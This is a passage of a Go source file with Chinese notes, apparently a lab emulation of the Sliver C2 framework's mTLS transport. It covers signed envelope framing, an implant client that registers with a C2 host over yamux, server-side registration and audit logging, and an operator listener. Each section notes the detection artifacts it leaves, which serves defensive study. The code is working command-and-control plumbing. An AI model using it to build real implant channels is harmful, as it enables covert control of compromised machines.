	for len(data) > 0 {
		num, typ, n := protowire.ConsumeTag(data)
		if n < 0 {
			return nil, errors.New("invalid register tag")
		}
		data = data[n:]
		if typ == protowire.BytesType {
			v, m := protowire.ConsumeBytes(data)
			if m < 0 {
				return nil, errors.New("invalid register field")
			}
			// 仅映射本卡关心的 6 个字符串字段，其余同 wire type 字段跳过
			switch num {
			case 1:
				reg.Name = string(v)
			case 2:
				reg.Hostname = string(v)
			case 3:
				reg.Uuid = string(v)
			case 7:
				reg.Os = string(v)
			case 8:
				reg.Arch = string(v)
			case 11:
				reg.ActiveC2 = string(v)
			}
			data = data[m:]
			continue
		}
		m := protowire.ConsumeFieldValue(num, typ, data)
		if m < 0 {
			return nil, errors.New("invalid unknown register field")
		}
		data = data[m:]
	}
	return reg, nil
}
```

条件：见卡头前提；本段为纯内存编解码，输入来自已验证的 TLS+签名信封；`labEnvelope`/`labRegister` 字段号与 `sliverpb/sliver.proto` 对应，真实生成类型及 `MsgType` 数值未在库内归档部分待核实。
检测/噪声：无独立行为，随主流程（信封读取、注册处理与响应写入）触发；不产生文件、网络或系统事件。

### 11. 信封写入、读取与超过 64 MiB 落盘

本段实现每流单帧的信封读写：`writeSignedEnvelope` 生成 74 字节 raw 签名并依次写签名、4 字节小端长度与 protobuf 负载（`tamper` 为真时翻转签名最后一字节，用于 `--bad-signature`）；`socketWriteEnvelope` 使用服务端签名密钥；`readSignedEnvelope` 按 `socketReadEnvelope` 的顺序读 74 字节、读长度、校验 `0 < len <= (2 GiB - 1)`、调 `readSocketEnvelopeData`、校验算法号与 keyID、验证 Ed25519 签名并解码；`readSocketEnvelopeData` 超过阈值时落临时文件；`classifyEnvelopeErr` 把错误归到 D02 短码。

```go
// mTLS会话与证书.go 第 11/13 段：信封写入、读取与超过 64 MiB 落盘
// writeAll：循环写直到全部字节写入；返回 nil 表示成功，失败返回底层错误。
func writeAll(w io.Writer, p []byte) error {
	for len(p) > 0 {
		n, err := w.Write(p)
		if err != nil {
			return err
		}
		// 写入 0 字节且无错误视为短写，避免死循环
		if n <= 0 {
			return io.ErrShortWrite
		}
		p = p[n:]
	}
	return nil
}

// writeSignedEnvelope：把信封编码、签名并按 [74B rawSig][uint32 LE len][payload] 写出。
// 输入连接、信封、签名私钥与 keyID；tamper 仅用于实验性破坏签名分支；失败返回包装错误。
func writeSignedEnvelope(connection net.Conn, env *labEnvelope, priv ed25519.PrivateKey, keyID uint64, tamper bool) error {
	data, err := encodeEnvelope(env)
	if err != nil {
		return fmt.Errorf("marshal envelope: %w", err)
	}
	rawSig := signRawBuf(priv, keyID, data)
	if tamper {
		// 翻转签名最后一个字节，服务端 ed25519.Verify 应失败并返回 invalid signature
		rawSig[minisignRawSigSize-1] ^= 0x01
	}
	// 先写固定 74 字节 raw 签名，写法与上游三段 Write 一致
	if err := writeAll(connection, rawSig); err != nil {
		return fmt.Errorf("write raw signature: %w", err)
	}
	// 长度uint32 小端，只计 protobuf 负载长度，不含 74 字节签名
	var lenBuf [4]byte
	binary.LittleEndian.PutUint32(lenBuf[:], uint32(len(data)))
	if err := writeAll(connection, lenBuf[:]); err != nil {
		return fmt.Errorf("write data length: %w", err)
	}
	// 最后写 protobuf 负载，对应上游 socketWriteEnvelope 的第三段 Write
	if err := writeAll(connection, data); err != nil {
		return fmt.Errorf("write data: %w", err)
	}
	return nil
}

// socketWriteEnvelope：服务端出站信封写入包装，对应上游 socketWriteEnvelope。
// 使用 rt.mat.ServerSignPriv 与 ServerSignKeyID（替代 minisign.SignRawBuf + 服务器私钥）。
func socketWriteEnvelope(rt *labRuntime, connection net.Conn, env *labEnvelope) error {
	if err := writeSignedEnvelope(connection, env, rt.mat.ServerSignPriv, rt.mat.ServerSignKeyID, false); err != nil {
		logEvent("ERROR", "mtls.envelope_write_failed", "", "", 2, "Envelope write error", "E_NET: "+err.Error(), "", -1, -1)
		return err
	}
	return nil
}

// readSignedEnvelope：读入一条带 74 字节 raw 签名的信封；resolve 按 keyID 返回公钥。
// 顺序对照 socketReadEnvelope：raw signature -> uint32 len -> readSocketEnvelopeData -> alg/keyID -> verify -> unmarshal。
func readSignedEnvelope(connection net.Conn, resolve func(uint64) (ed25519.PublicKey, error)) (*labEnvelope, error) {
	rawSigBuf := make([]byte, minisignRawSigSize)
	// 第 1 段：读满 74 字节原始签名，任一截断都直接返回错误
	if _, err := io.ReadFull(connection, rawSigBuf); err != nil {
		return nil, err
	}
	dataLengthBuf := make([]byte, 4)
	// 第 2 段：读 4 字节小端长度；不足 4 字节返回错误
	if _, err := io.ReadFull(connection, dataLengthBuf); err != nil {
		return nil, err
	}
	dataLength := int(binary.LittleEndian.Uint32(dataLengthBuf))
	// 与上游一致：长度必须大于 0 且不超过 ServerMaxMessageSize = 2 GiB - 1
	if dataLength <= 0 || dataLength > serverMaxMessageSize {
		return nil, errors.New("[mtls] invalid data length")
	}
	// 第 3 段：读取负载；超过 64 MiB 时由 readSocketEnvelopeData 先落临时文件
	dataBuf, err := readSocketEnvelopeData(connection, dataLength, socketEnvelopeDiskSpoolThreshold)
	if err != nil {
		return nil, err
	}
	// 第 4 段：算法号必须为 EdDSA（0x6445），随后按 keyID 找公钥
	algorithm := binary.LittleEndian.Uint16(rawSigBuf[:2])
	if algorithm != minisignEdDSA {
		return nil, errors.New("[mtls] unsupported signature algorithm")
	}
	keyID := binary.LittleEndian.Uint64(rawSigBuf[2:10])
	pubKey, err := resolve(keyID)
	if err != nil {
		return nil, err
	}
	// 第 5 段：对 protobuf 原始字节做 Ed25519 验证，失败返回 invalid signature
	if !ed25519.Verify(pubKey, dataBuf, rawSigBuf[10:]) {
		return nil, errors.New("[mtls] invalid signature")
	}
	// 第 6 段：验签通过后才解析 protobuf Envelope
	env, err := decodeEnvelope(dataBuf)
	if err != nil {
		return nil, fmt.Errorf("unmarshal envelope: %w", err)
	}
	return env, nil
}

// socketReadEnvelope：服务端入站信封读取包装，按 keyID 查本地构建记录公钥（模拟 lookupImplantSigKey）。
func socketReadEnvelope(rt *labRuntime, connection net.Conn) (*labEnvelope, error) {
	dbDir := newPaths(rt.cfg.SliverRootDir).DB
	return readSignedEnvelope(connection, func(keyID uint64) (ed25519.PublicKey, error) {
		pub, _, err := lookupImplantSigKey(dbDir, keyID)
		return pub, err
	})
}

// readSocketEnvelopeData：按长度读取信封负载；超过 inMemoryLimit 时先写临时文件再读回。
// 输入 reader、声明长度 dataLength、内存阈值 inMemoryLimit；返回完整负载或读取/创建/写入错误。
func readSocketEnvelopeData(reader io.Reader, dataLength int, inMemoryLimit int) ([]byte, error) {
	// 未超过阈值：一次分配并 io.ReadFull，路径与上游一致
	if dataLength <= inMemoryLimit {
		dataBuf := make([]byte, dataLength)
		if _, err := io.ReadFull(reader, dataBuf); err != nil {
			return nil, err
		}
		return dataBuf, nil
	}
	// 超过阈值：创建临时文件并 defer 关闭与删除，正常/出错路径都不残留文件
	tmpFile, err := os.CreateTemp("", "sliver-envelope-*")
	if err != nil {
		return nil, err
	}
	tmpPath := tmpFile.Name()
	defer func() {
		_ = tmpFile.Close()
		_ = os.Remove(tmpPath)
	}()
	// 分块大小取 1 MiB 与 dataLength 的较小值，限制读网络期间峰值缓冲
	chunkSize := socketEnvelopeReadChunkSize
	if dataLength < chunkSize {
		chunkSize = dataLength
	}
	chunkBuf := make([]byte, chunkSize)
	remaining := dataLength
	for remaining > 0 {
		nextRead := chunkSize
		if remaining < nextRead {
			nextRead = remaining
		}
		// 每块必须读满再写盘；ErrUnexpectedEOF 等错误向上返回，defer 负责清理临时文件
		if _, err := io.ReadFull(reader, chunkBuf[:nextRead]); err != nil {
			return nil, err
		}
		if _, err := tmpFile.Write(chunkBuf[:nextRead]); err != nil {
			return nil, err
		}
		remaining -= nextRead
	}
	// 回卷到文件头后按 dataLength 一次性读回内存（上游同样保留完整切片分配）
	if _, err := tmpFile.Seek(0, io.SeekStart); err != nil {
		return nil, err
	}
	dataBuf := make([]byte, dataLength)
	if _, err := io.ReadFull(tmpFile, dataBuf); err != nil {
		return nil, err
	}
	return dataBuf, nil
}

// classifyEnvelopeErr：把信封读写错误映射为 D02 退出码与短码，用于日志 rc/err。
// 非法长度归 E_FRAME(3)，算法/keyID/签名/解包错误归 E_VERIFY(3)，其余传输错误归 E_NET(2)。
func classifyEnvelopeErr(err error) (int, string) {
	msg := err.Error()
	switch {
	case strings.Contains(msg, "invalid data length"):
		return 3, "E_FRAME"
	case strings.Contains(msg, "unsupported signature algorithm"),
		strings.Contains(msg, "unknown implant signature key"),
		strings.Contains(msg, "signature key id mismatch"),
		strings.Contains(msg, "invalid signature"),
		strings.Contains(msg, "unmarshal envelope"):
		return 3, "E_VERIFY"
	default:
		return 2, "E_NET"
	}
}
```

条件：见卡头前提；`readSocketEnvelopeData` 在超过 64 MiB 时会在系统临时目录创建 `sliver-envelope-*` 文件并读取完成后删除；`--selftest` 以 64 字节输入、16 字节阈值验证落盘分支，不产生大内存分配。
检测/噪声：>64 MiB 信封在服务端临时目录产生短生命周期文件（创建、1 MiB 分块写入、删除），可被文件审计与 Sysmon 11 记录，同时伴随接近 `dataLength` 的堆分配；普通小信封只产生内存操作。`--bad-signature`/`--unknown-key` 触发服务端 `mtls.stream_read_failed` 错误日志并关闭 yamux 会话。

### 12. 植入体客户端、失败分支与操作员连接

本段实现 `runClient`：`--target operator` 时用操作员证书连接操作员 TLS 监听并记录握手结果；默认植入体路径用 `MtlsImplantCA` 签发的客户端证书连接 `<C2_HOST>:<MTLS_PORT>`，`--legacy-no-preface` 只写 `LEGACY\n` 探针，正常路径写 `MUX/1` 后建 `yamux.Client` 会话，开流写入带 74 字节签名的 `Register` 信封，再 `session.Accept()` 读取服务端新开的响应流并用服务器公钥验签；`--bad-signature`/`--unknown-key` 分别篡改签名与使用未登记 keyID。

```go
// mTLS会话与证书.go 第 12/13 段：植入体客户端、失败分支与操作员连接
// classifyDialErr：把 tls.DialWithDialer 错误归类为 D02 退出码与短码；证书/握手校验失败 E_VERIFY，超时 E_TIMEOUT，其余 E_NET。
func classifyDialErr(err error) (int, string) {
	msg := strings.ToLower(err.Error())
	if strings.Contains(msg, "certificate") || strings.Contains(msg, "x509") || strings.Contains(msg, "tls:") {
		return 3, "E_VERIFY"
	}
	var ne net.Error
	if errors.As(err, &ne) && ne.Timeout() {
		return 2, "E_TIMEOUT"
	}
	return 2, "E_NET"
}

// tlsVersionName：把 TLS 版本常量转为可读名；未知版本返回十六进制文本。
func tlsVersionName(v uint16) string {
	switch v {
	case tls.VersionTLS13:
		return "TLS1.3"
	case tls.VersionTLS12:
		return "TLS1.2"
	default:
		return fmt.Sprintf("0x%04x", v)
	}
}

// runClient：客户端入口；返回 D02 退出码（0/2/3）。连接前已完成配置与材料校验。
// 目标为 operator 时只做 TLS 握手与证书校验；目标为 implant 时按 MUX/1 + yamux 收发一条 Register 信封。
func runClient(cfg *Config, mat *labMaterial) int {
	start := time.Now()
	// 操作员目标：TLS 1.3 双向认证 + 服务端 VerifyConnection 校验 CN 前缀
	if cfg.Target == "operator" {
		addr := net.JoinHostPort(cfg.Host, strconv.Itoa(int(cfg.OperatorPort)))
		conn, err := tls.DialWithDialer(&net.Dialer{Timeout: 5 * time.Second}, "tcp", addr,
			buildOperatorClientTLSConfig(mat, cfg.Host))
		if err != nil {
			rc, short := classifyDialErr(err)
			logEvent("ERROR", "operator.handshake_failed", "", "", rc, "operator mTLS handshake failed",
				short+": "+err.Error(), addr, -1, int(time.Since(start).Milliseconds()))
			return rc
		}
		defer conn.Close()
		state := conn.ConnectionState()
		cn := ""
		if len(state.PeerCertificates) > 0 {
			cn = state.PeerCertificates[0].Subject.CommonName
		}
		logEvent("INFO", "operator.handshake_ok", "", "", 0,
			fmt.Sprintf("operator mTLS handshake ok: tls=%s peer_cn=%s", tlsVersionName(state.Version), cn),
			"", addr, -1, int(time.Since(start).Milliseconds()))
		return 0
	}
	remote := net.JoinHostPort(cfg.Host, strconv.Itoa(int(cfg.MTLSPort)))
	conn, err := tls.DialWithDialer(&net.Dialer{Timeout: 5 * time.Second}, "tcp", remote,
		buildImplantClientTLSConfig(mat, cfg.Host))
	if err != nil {
		rc, short := classifyDialErr(err)
		logEvent("ERROR", "client.connect_failed", "", "", rc, "mTLS connect failed",
			short+": "+err.Error(), remote, -1, int(time.Since(start).Milliseconds()))
		return rc
	}
	defer conn.Close()
	logEvent("INFO", "client.tls_ok", "", "", 0,
		"mTLS handshake ok: tls="+tlsVersionName(conn.ConnectionState().Version), "", remote, -1,
		int(time.Since(start).Milliseconds()))
	// legacy 探针：发送非 MUX/1 字节，触发服务端 Peek 比对失败与 warn 拒绝
	if cfg.LegacyNoPreface {
		if werr := writeAll(conn, []byte("LEGACY\n")); werr != nil {
			logEvent("ERROR", "client.legacy_failed", "", "", 2, "write legacy probe failed",
				"E_NET: "+werr.Error(), remote, -1, -1)
			return 2
		}
		logEvent("INFO", "client.legacy_probe", "", "", 0,
			"sent non-MUX/1 preface; server is expected to warn and reject", "", remote, 7, -1)
		time.Sleep(200 * time.Millisecond)
		return 0
	}
	// 正常路径：先发 5 字节 MUX/1 前言，再建立 yamux 客户端会话
	if werr := writeAll(conn, mtlsYamuxPrefaceBytes); werr != nil {
		logEvent("ERROR", "client.preface_failed", "", "", 2, "write MUX/1 preface failed",
			"E_NET: "+werr.Error(), remote, -1, -1)
		return 2
	}
	session, err := yamux.Client(conn, nil)
	if err != nil {
		logEvent("ERROR", "client.yamux_failed", "", "", 2, "yamux client init failed",
			"E_NET: "+err.Error(), remote, -1, -1)
		return 2
	}
	defer session.Close()
	// 构造 Register：Uuid 作为 16 位十六进制 session_id，ActiveC2 固定 mtls://<host>:<port>
	sid := randomHex(8)
	activeC2 := "mtls://" + net.JoinHostPort(cfg.Host, strconv.Itoa(int(cfg.MTLSPort)))
	reg := &labRegister{
		Name: "lab-implant", Hostname: "lab-host", Uuid: sid, Os: "lab", Arch: "lab", ActiveC2: activeC2,
	}
	env := &labEnvelope{Type: labMsgRegister, Data: encodeRegister(reg)}
	// 选择签名密钥：正常从构建记录派生；--unknown-key 用随机未登记密钥并偏移 keyID
	signPriv := ed25519.PrivateKey(nil)
	keyID := uint64(0)
	if cfg.UnknownKey {
		_, priv, kerr := ed25519.GenerateKey(rand.Reader)
		if kerr != nil {
			logEvent("ERROR", "client.connect_failed", "", "", 2, "generate unknown key failed", "E_INTERNAL", remote, -1, -1)
			return 2
		}
		signPriv = priv
		digest := sha256.Sum256(priv.Public().(ed25519.PublicKey))
		// 加 1 确保 keyID 不与任何已登记构建冲突（实验假设无碰撞）
		keyID = binary.LittleEndian.Uint64(digest[:8]) + 1
	} else {
		kID, _, priv, kerr := deriveImplantSigningKey(mat.Build.PeerPrivateKey)
		if kerr != nil {
			logEvent("ERROR", "client.connect_failed", sid, "", 3, "derive implant signing key failed",
				"E_VERIFY: "+kerr.Error(), remote, -1, -1)
			return 3
		}
		signPriv, keyID = priv, kID
	}
	// 每条消息新开一条 yamux 流，写一条签名信封后关闭流（上游由植入体 WriteEnvelope + Close）
	stream, err := session.Open()
	if err != nil {
		logEvent("ERROR", "client.connect_failed", sid, "", 2, "yamux open stream failed",
			"E_NET: "+err.Error(), remote, -1, -1)
		return 2
	}
	if werr := writeSignedEnvelope(stream, env, signPriv, keyID, cfg.BadSignature); werr != nil {
		stream.Close()
		logEvent("ERROR", "client.connect_failed", sid, "", 2, "write signed envelope failed",
			"E_NET: "+werr.Error(), remote, -1, -1)
		return 2
	}
	stream.Close()
	// 服务端收到 ID==0 的 handler 后通过新流回写响应；客户端在 Accept 中读并验证服务器 raw 签名
	respCh := make(chan *labEnvelope, 1)
	errCh := make(chan error, 1)
	go func() {
		rst, aerr := session.Accept()
		if aerr != nil {
			errCh <- aerr
			return
		}
		defer rst.Close()
		resp, rerr := readSignedEnvelope(rst, func(id uint64) (ed25519.PublicKey, error) {
			// 只接受本地 envelope-server.pub 对应的 keyID，避免任意 keyID 绕过
			if id != mat.ServerSignKeyID {
				return nil, fmt.Errorf("signature key id mismatch: %d", id)
			}
			return mat.ServerSignPub, nil
		})
		if rerr != nil {
			errCh <- rerr
			return
		}
		respCh <- resp
	}()
	select {
	case resp := <-respCh:
		// 响应信封 ID 必须非 0（上游用 ID 区分请求/响应）；为 0 视为协议异常
		if resp.ID == 0 {
			logEvent("ERROR", "client.response_invalid", sid, "", 3, "server response envelope has zero ID",
				"E_VERIFY: response id=0", remote, len(resp.Data), int(time.Since(start).Milliseconds()))
			return 3
		}
		logEvent("INFO", "client.session_ok", sid, "", 0,
			fmt.Sprintf("response envelope verified: id=%d type=%d active_c2=%s", resp.ID, resp.Type, activeC2),
			"", remote, len(resp.Data), int(time.Since(start).Milliseconds()))
		return 0
	case rerr := <-errCh:
		// 服务端因 bad-signature/unknown-key 关闭会话时，对端观察为会话 EOF/重置，统一归 E_VERIFY
		rc, short := classifyEnvelopeErr(rerr)
		if cfg.BadSignature || cfg.UnknownKey {
			rc, short = 3, "E_VERIFY"
		} else if errors.Is(rerr, io.EOF) || strings.Contains(rerr.Error(), "EOF") {
			rc, short = 3, "E_VERIFY"
		}
		logEvent("ERROR", "client.response_failed", sid, "", rc, "server closed session before response",
			short+": "+rerr.Error(), remote, -1, int(time.Since(start).Milliseconds()))
		return rc
	case <-time.After(5 * time.Second):
		// 5 秒内无响应流或读取未完成，按 D02 本地等待超时处理
		logEvent("ERROR", "client.response_timeout", sid, "", 2, "waiting for server response timed out",
			"E_TIMEOUT: 5s", remote, -1, 5000)
		return 2
	}
}
```

条件：见卡头前提；客户端只连接 `<C2_HOST>` 上自建服务端；`--mode client` 需要先启动 `server` 生成 `<SLIVER_ROOT_DIR>` 材料；`--target operator` 仅用于验证操作员 TLS 配置，不做 gRPC 方法调用。
检测/噪声：每次运行产生到 `<C2_HOST>:<MTLS_PORT>`（或操作员端口）的 TCP 连接与 TLS 1.3 握手；`--legacy-no-preface` 客户端发送明文 `LEGACY\n` 后断开，服务端记 `mtls.legacy_rejected`；`--bad-signature`/`--unknown-key` 客户端发送被拒信封并等待，服务端记 `mtls.stream_read_failed` 并关闭会话。

### 13. 注册处理、审计落盘、操作员监听、自检与入口

本段实现服务端业务与入口：`handleRegister` 解码 `Register` 子集、校验或生成 16 位十六进制 `session_id`、写 `logs/audit.json`（模拟 Sliver `audit.json` 的新会话 Warn 记录，`msg` 内嵌 Session/Register JSON，含 `ActiveC2`）与 `logs/sliver.json` 操作记录，并返回 `ID=1` 的响应信封；`runOperatorListener` 用 `OperatorCA` 配置监听并执行 TLS 握手以触发 `validateOperatorClientCertificate`；`runSelftest` 只在内存验证编解码、raw 签名与落盘分支；`runServer` 编排监听与优雅停止；`main` 完成配置合并、日志级别设置与模式分派。

```go
// mTLS会话与证书.go 第 13/13 段：注册处理、审计落盘、操作员监听、自检与入口
// validSessionID：检查 16 位小写十六进制 D02 session_id；非法返回 false。
func validSessionID(s string) bool {
	if len(s) != 16 {
		return false
	}
	for _, c := range s {
		if !((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f')) {
			return false
		}
	}
	return true
}

// randomHex：生成 n 字节密码学随机数并编码为小写十六进制；随机源失败返回空串（调用方按异常处理）。
func randomHex(n int) string {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return ""
	}
	return hex.EncodeToString(buf)
}

// handleRegister：labMsgRegister 的 handler；输入运行时、连接与入站信封，返回响应信封或 nil。
// 失败分支：Register 解码失败记 WARN 并丢弃；sid 非法时改用随机 16 位十六进制；审计写失败只记 WARN。
func handleRegister(rt *labRuntime, conn *implantConnection, env *labEnvelope) *labEnvelope {
	reg, err := decodeRegister(env.Data)
	if err != nil {
		logEvent("WARN", "mtls.register_invalid", conn.ID, "", 3, "failed to decode Register payload",
			"E_VERIFY: "+err.Error(), conn.RemoteAddr, len(env.Data), -1)
		return nil
	}
	sid := strings.ToLower(reg.Uuid)
	// 服务端注册时生成/校正 session_id：非 16 位小写十六进制则生成随机值写回 Register.Uuid
	if !validSessionID(sid) {
		sid = randomHex(8)
		if sid == "" {
			logEvent("ERROR", "mtls.register_invalid", "", "", 2, "random session id generation failed",
				"E_INTERNAL", conn.RemoteAddr, -1, -1)
			return nil
		}
		reg.Uuid = sid
	}
	conn.ID = sid
	logEvent("INFO", "mtls.register", sid, "", 0,
		fmt.Sprintf("Register decoded: ActiveC2=%s", reg.ActiveC2), "", conn.RemoteAddr, len(env.Data), -1)
	// 写审计与操作日志失败不终止会话，只记 WARN 供清理/权限排查
	if aerr := appendAuditRecord(rt, sid, conn.RemoteAddr, reg); aerr != nil {
		logEvent("WARN", "audit.write_failed", sid, "", 0, "audit record write failed",
			"E_PERM: "+aerr.Error(), conn.RemoteAddr, -1, -1)
	}
	body, merr := json.Marshal(map[string]any{"ok": true, "session_id": sid, "active_c2": reg.ActiveC2})
	if merr != nil {
		logEvent("ERROR", "mtls.register_invalid", sid, "", 2, "marshal response failed", "E_INTERNAL: "+merr.Error(), conn.RemoteAddr, -1, -1)
		return nil
	}
	return &labEnvelope{ID: 1, Type: env.Type, Data: body}
}

// appendJSONLine：向指定文件追加一行 JSON（0600 权限，自动建父目录）；供审计与操作日志复用。
func appendJSONLine(path string, v any) error {
	if err := os.MkdirAll(filepath.Dir(path), 0700); err != nil {
		return err
	}
	line, err := json.Marshal(v)
	if err != nil {
		return err
	}
	f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0600)
	if err != nil {
		return err
	}
	defer f.Close()
	if _, err := f.Write(append(line, '\n')); err != nil {
		return err
	}
	return nil
}

// appendAuditRecord：把新会话写入 logs/audit.json 与 logs/sliver.json，模拟 Sliver 审计与根日志字段。
// audit.json 每行含 level=warning、msg 为 Session/Register JSON 字符串；sliver.json 含 ActiveC2 与 session_id。
func appendAuditRecord(rt *labRuntime, sid, remote string, reg *labRegister) error {
	p := newPaths(rt.cfg.SliverRootDir)
	// 内层 JSON 对应 server/log/audit.go 的 auditLogNewSessionMsg{Session, Register}
	inner, err := json.Marshal(map[string]any{
		"Session": map[string]any{
			"ID": sid, "Name": reg.Name, "Hostname": reg.Hostname, "Uuid": reg.Uuid,
			"Transport": "mtls", "RemoteAddress": remote,
		},
		"Register": map[string]any{
			"Name": reg.Name, "Hostname": reg.Hostname, "Uuid": reg.Uuid,
			"Os": reg.Os, "Arch": reg.Arch, "ActiveC2": reg.ActiveC2,
		},
	})
	if err != nil {
		return err
	}
	now := time.Now().UTC().Format(time.RFC3339Nano)
	// audit.json：logrus JSONFormatter 风格，msg 为字符串形式的嵌套 JSON
	auditLine := map[string]any{"level": "warning", "msg": string(inner), "time": now}
	if err := appendJSONLine(filepath.Join(p.Logs, "audit.json"), auditLine); err != nil {
		return err
	}
	// sliver.json：实验用结构化补充字段，便于按 ActiveC2 与 session_id 检索
	sliverLine := map[string]any{
		"level": "info", "time": now, "session_id": sid, "active_c2": reg.ActiveC2,
		"msg": fmt.Sprintf("Registered new mtls session uuid=%s active_c2=%s", reg.Uuid, reg.ActiveC2),
	}
	return appendJSONLine(filepath.Join(p.Logs, "sliver.json"), sliverLine)
}

// runOperatorListener：启动操作员 TLS 监听（gRPC/mTLS 等效证书校验路径）；每个连接完成握手并记录结果。
// 输入运行时与上下文，返回监听器；Accept 错误在上下文取消或监听器关闭时静默退出。
func runOperatorListener(rt *labRuntime, ctx context.Context) (net.Listener, error) {
	addr := net.JoinHostPort(rt.cfg.Host, strconv.Itoa(int(rt.cfg.OperatorPort)))
	ln, err := tls.Listen("tcp", addr, buildOperatorServerTLSConfig(rt.mat))
	if err != nil {
		return nil, err
	}
	logEvent("INFO", "operator.listener_start", "", "", 0,
		"Starting gRPC/mTLS-equivalent operator listener (OperatorCA, RequireAndVerifyClientCert, TLS1.3, ValidateOperatorClientCertificate)",
		"", addr, -1, -1)
	go func() {
		defer guardPanic("operator.accept_panic", "operator accept loop")
		for {
			conn, err := ln.Accept()
			if err != nil {
				if ctx.Err() != nil {
					return
				}
				var opErr *net.OpError
				if errors.As(err, &opErr) && opErr.Op == "accept" {
					return
				}
				logEvent("ERROR", "operator.accept_failed", "", "", 2, "operator accept failed",
					"E_NET: "+err.Error(), addr, -1, -1)
				continue
			}
			go func(conn net.Conn) {
				defer guardPanic("operator.conn_panic", "operator connection")
				defer conn.Close()
				tc, ok := conn.(*tls.Conn)
				if !ok {
					return
				}
				// 显式触发握手，使 ClientCAs 与 VerifyConnection 在此执行；超时 5 秒避免挂起
				_ = tc.SetDeadline(time.Now().Add(5 * time.Second))
				if err := tc.Handshake(); err != nil {
					logEvent("WARN", "operator.handshake_failed", "", "", 3, "operator TLS handshake rejected",
						"E_VERIFY: "+err.Error(), conn.RemoteAddr().String(), -1, -1)
					return
				}
				state := tc.ConnectionState()
				cn := ""
				if len(state.PeerCertificates) > 0 {
					cn = state.PeerCertificates[0].Subject.CommonName
				}
				logEvent("INFO", "operator.auth_ok", "", "", 0,
					fmt.Sprintf("operator client certificate verified: cn=%s tls=%s", cn, tlsVersionName(state.Version)),
					"", conn.RemoteAddr().String(), -1, -1)
			}(conn)
		}
	}()
	return ln, nil
}
```
```go

// runSelftest：只读自检；验证 Envelope/Register 往返、74 字节 raw 签名与落盘分支，不监听、不联网、不写根目录。
// 返回 0 表示全部通过，3 表示任一项失败（E_VERIFY/E_FRAME）。
func runSelftest(cfg *Config) int {
	logEvent("INFO", "selftest.begin", "", "", 0, "read-only selftest: no listener, no network, no root-dir writes", "", "", -1, -1)
	// 1) Envelope 编解码往返
	env := &labEnvelope{ID: 7, Type: labMsgRegister, Data: []byte(`{"ok":true}`), UnknownMessageType: false}
	rawEnv, err := encodeEnvelope(env)
	if err != nil {
		logEvent("ERROR", "selftest.begin", "", "", 3, "encodeEnvelope failed", "E_VERIFY: "+err.Error(), "", -1, -1)
		return 3
	}
	dec, err := decodeEnvelope(rawEnv)
	if err != nil || dec.ID != env.ID || dec.Type != env.Type || !bytes.Equal(dec.Data, env.Data) || dec.UnknownMessageType {
		logEvent("ERROR", "selftest.begin", "", "", 3, "envelope roundtrip mismatch", "E_VERIFY: encode/decode mismatch", "", -1, -1)
		return 3
	}
	// 2) Register 子集编解码往返（ActiveC2 与 Uuid 必须保留）
	activeC2 := "mtls://" + net.JoinHostPort(cfg.Host, strconv.Itoa(int(cfg.MTLSPort)))
	reg := &labRegister{Name: "lab-implant", Hostname: "lab-host", Uuid: randomHex(8), Os: "lab", Arch: "lab", ActiveC2: activeC2}
	reg2, err := decodeRegister(encodeRegister(reg))
	if err != nil || reg2.Uuid != reg.Uuid || reg2.ActiveC2 != activeC2 || reg2.Name != reg.Name {
		logEvent("ERROR", "selftest.begin", "", "", 3, "register roundtrip mismatch", "E_VERIFY: register mismatch", "", -1, -1)
		return 3
	}
	// 3) 74 字节 raw 签名布局与 Ed25519 验证（含篡改应用）
	pub, priv, gerr := ed25519.GenerateKey(rand.Reader)
	if gerr != nil {
		logEvent("ERROR", "selftest.begin", "", "", 2, "generate selftest key failed", "E_INTERNAL: "+gerr.Error(), "", -1, -1)
		return 2
	}
	sig := signRawBuf(priv, 0x1122334455667788, rawEnv)
	if verr := verifyRawSig(pub, 0x1122334455667788, sig, rawEnv); verr != nil {
		logEvent("ERROR", "selftest.begin", "", "", 3, "raw signature verify failed", "E_VERIFY: "+verr.Error(), "", -1, -1)
		return 3
	}
	// 4) 落盘分支：64 字节负载、16 字节阈值，强制走 os.CreateTemp 路径并清理
	payload := make([]byte, 64)
	for i := range payload {
		payload[i] = byte(i)
	}
	spooled, err := readSocketEnvelopeData(bytes.NewReader(payload), len(payload), 16)
	if err != nil || !bytes.Equal(spooled, payload) {
		logEvent("ERROR", "selftest.begin", "", "", 3, "spool branch failed", "E_VERIFY: readSocketEnvelopeData mismatch", "", -1, -1)
		return 3
	}
	summary := fmt.Sprintf("selftest ok: host=%s mtls_port=%d root=%s mode=%s check=envelope,register,rawsig,spool_gt_limit no_listen=1 no_network=1",
		cfg.Host, cfg.MTLSPort, cfg.SliverRootDir, cfg.Mode)
	logEvent("INFO", "selftest.ok", "", "", 0, summary, "", "", len(payload), -1)
	fmt.Println(summary)
	return 0
}

// reportFatal：把受控或普通错误写成 fatal 日志并返回 D02 退出码；输入事件名、错误与 remote。
func reportFatal(event string, err error, remote string) int {
	rc, short, detail := 2, "E_INTERNAL", err.Error()
	var ce *cardError
	if errors.As(err, &ce) {
		rc, short, detail = ce.code, ce.short, ce.detail
	}
	logEvent("ERROR", "fatal", "", "", rc, event, short+": "+detail, remote, -1, -1)
	return rc
}

// runServer：服务端入口；准备材料、启动植入体 mTLS 与操作员监听，等待上下文取消后关闭监听。
// 失败分支：材料错误按 E_PERM/E_VERIFY/E_INTERNAL 返回；植入体监听绑定失败按 E_PERM/E_NET 返回。
func runServer(ctx context.Context, cfg *Config) int {
	mat, err := ensureMaterial(cfg)
	if err != nil {
		return reportFatal("material.prepare_failed", err, "")
	}
	rt := &labRuntime{
		cfg: cfg, mat: mat,
		handlers: map[uint32]serverHandler{labMsgRegister: handleRegister},
	}
	implantAddr := net.JoinHostPort(cfg.Host, strconv.Itoa(int(cfg.MTLSPort)))
	ln, err := StartMutualTLSListener(rt)
	if err != nil {
		rc, short := 2, "E_NET"
		if errors.Is(err, os.ErrPermission) || errors.Is(err, syscall.EACCES) || errors.Is(err, syscall.EPERM) {
			rc, short = 4, "E_PERM"
		}
		logEvent("ERROR", "fatal", "", "", rc, "mTLS listener bind failed", short+": "+err.Error(), implantAddr, -1, -1)
		return rc
	}
	defer ln.Close()
	// 操作员监听为对照分支；启动失败只告警，不影响植入体 mTLS 监听
	opLn, opErr := runOperatorListener(rt, ctx)
